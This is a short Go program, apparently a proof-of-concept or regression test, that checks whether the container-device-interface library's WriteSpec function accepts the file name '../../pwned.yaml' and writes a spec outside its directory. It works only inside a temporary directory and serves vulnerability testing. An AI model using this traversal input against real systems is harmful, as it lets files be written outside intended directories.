package main

import (
	"fmt"
	"os"
	"path/filepath"
	"tags.cncf.io/container-device-interface/pkg/cdi"
	cdispec "tags.cncf.io/container-device-interface/specs-go"
)

func main() {
	tmpDir, _ := os.MkdirTemp("", "cdi-test")
	defer os.RemoveAll(tmpDir)

	specDir := filepath.Join(tmpDir, "etc/cdi")
	os.MkdirAll(specDir, 0755)

	cache, err := cdi.NewCache(cdi.WithSpecDirs(specDir))
	if err != nil {
		fmt.Printf("Failed to create cache: %v\n", err)
		return
	}

	spec := &cdispec.Spec{
		Version: "0.4.0",
		Kind:    "vendor.com/class",
		Devices: []cdispec.Device{
			{
				Name: "dev1",
				ContainerEdits: cdispec.ContainerEdits{
					Env: []string{"FOO=BAR"},
				},
			},
		},
	}

	// Try to write outside the spec directory
	pwnedPath := filepath.Join(tmpDir, "pwned.yaml")
	err = cache.WriteSpec(spec, "../../pwned.yaml")

	if err != nil {
		fmt.Printf("WriteSpec returned error: %v\n", err)
	}

	if _, err := os.Stat(pwnedPath); err == nil {
		fmt.Printf("VULNERABILITY: Successfully wrote to %s\n", pwnedPath)
	} else {
		fmt.Println("Did not write to pwned.yaml (expected if fixed or failed for other reasons)")
	}
}
